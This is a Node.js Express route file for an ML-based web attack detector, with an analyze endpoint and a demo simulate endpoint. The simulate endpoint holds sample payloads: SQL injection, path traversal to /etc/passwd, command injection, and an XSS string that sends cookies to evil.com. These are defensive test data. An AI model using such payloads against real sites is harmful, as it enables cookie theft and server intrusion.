/**
 * Attack Routes – /api/attack
 * POST /analyze  – Analyze a request with ML
 * POST /simulate – Simulate attack/safe requests (demo)
 */
const express = require("express");
const { protect } = require("../middleware/auth");
const { predict } = require("../services/mlService");
const { sendAttackAlert } = require("../services/alertService");
const Log = require("../models/Log");

const router = express.Router();

// ── POST /api/attack/analyze ───────────────────────────────────────────────
router.post("/analyze", protect, async (req, res) => {
  try {
    const { url, method, headers, body: reqBody, ip } = req.body;

    if (!url) {
      return res.status(400).json({ success: false, error: "url is required" });
    }

    // Call ML service
    const mlResult = await predict({
      url,
      method: method || "GET",
      headers: headers || {},
      body: reqBody || "",
      ip: ip || req.ip,
      userAgent: req.headers["user-agent"],
    });

    // Build log entry
    const action = mlResult.is_attack ? "blocked" : "allowed";

    const log = await Log.create({
      ip: ip || req.ip,
      method: method || "GET",
      url,
      userAgent: req.headers["user-agent"],
      headers: headers || {},
      body: reqBody || "",
      isAttack: mlResult.is_attack,
      prediction: mlResult.prediction,
      label: mlResult.label,
      confidence: mlResult.confidence,
      riskScore: mlResult.risk_score,
      riskLevel: mlResult.risk_level,
      attackType: mlResult.attack_type,
      action,
      processingTimeMs: mlResult.processingTimeMs,
    });

    // Send alert if attack (non-blocking)
    if (mlResult.is_attack && req.user.alertEmail) {
      sendAttackAlert(log, req.user.alertEmail).catch(console.error);
      await Log.findByIdAndUpdate(log._id, { alertSent: true });
    }

    // Emit real-time event via Socket.io (attached to req.app)
    const io = req.app.get("io");
    if (io) {
      io.emit("new_log", {
        ...log.toObject(),
        mlResult,
      });
    }

    res.json({
      success: true,
      result: mlResult,
      action,
      logId: log._id,
    });
  } catch (err) {
    if (err.code === "ECONNREFUSED" || err.code === "ECONNABORTED") {
      return res.status(503).json({ success: false, error: "ML service unavailable" });
    }
    res.status(500).json({ success: false, error: err.message });
  }
});

// ── POST /api/attack/simulate ─────────────────────────────────────────────
// Demo endpoint – sends pre-built attack/safe payloads
router.post("/simulate", protect, async (req, res) => {
  const { type = "random" } = req.body;

  const samples = {
    sql_injection: [
      { url: "/api/users?id=1 OR 1=1--", method: "GET", body: "" },
      { url: "/api/products?id=5 OR 1=1", method: "GET", body: "" },
    ],
    xss: [
      { url: "/search", method: "POST", body: "q=<script>document.location='https://evil.com?c='+document.cookie</script>" },
      { url: "/comment", method: "POST", body: "text=<img src=x onerror=alert(document.cookie)>" },
    ],
    path_traversal: [
      { url: "/download?file=../../../../etc/passwd", method: "GET", body: "" },
      { url: "/api/config?file=..%2F..%2F..%2Fetc%2Fpasswd", method: "GET", body: "" },
    ],
    command_injection: [
      { url: "/exec?cmd=ls%20-al%20/etc;uname -a", method: "GET", body: "" },
      { url: "/run?cmd=$(whoami)", method: "GET", body: "" },
    ],
    safe: [
      { url: "/api/products?category=electronics&page=2", method: "GET", body: "" },
      { url: "/home", method: "GET", body: "" },
      { url: "/api/search?q=react+tutorial", method: "GET", body: "" },
    ],
  };

  const attackTypes = ["sql_injection", "xss", "path_traversal", "command_injection", "safe"];
  const chosenType = type === "random" ? attackTypes[Math.floor(Math.random() * attackTypes.length)] : type;
  const chosenSamples = samples[chosenType] || samples.safe;
  const sample = chosenSamples[Math.floor(Math.random() * chosenSamples.length)];
  sample.ip = "192.168.1." + Math.floor(Math.random() * 254 + 1);

  // Reuse analyze logic by calling ML directly
  try {
    const mlResult = await predict({
      ...sample,
      headers: { "x-simulated": "true" },
      userAgent: "SimulatedClient/1.0",
    });

    const log = await Log.create({
      ip: sample.ip,
      method: sample.method,
      url: sample.url,
      userAgent: "SimulatedClient/1.0",
      body: sample.body,
      isAttack: mlResult.is_attack,
      prediction: mlResult.prediction,
      label: mlResult.label,
      confidence: mlResult.confidence,
      riskScore: mlResult.risk_score,
      riskLevel: mlResult.risk_level,
      attackType: mlResult.attack_type,
      action: mlResult.is_attack ? "blocked" : "allowed",
    });

    const io = req.app.get("io");
    if (io) io.emit("new_log", log.toObject());

    res.json({ success: true, simulated: chosenType, result: mlResult, logId: log._id });
  } catch (err) {
    res.status(500).json({ success: false, error: err.message });
  }
});

module.exports = router;
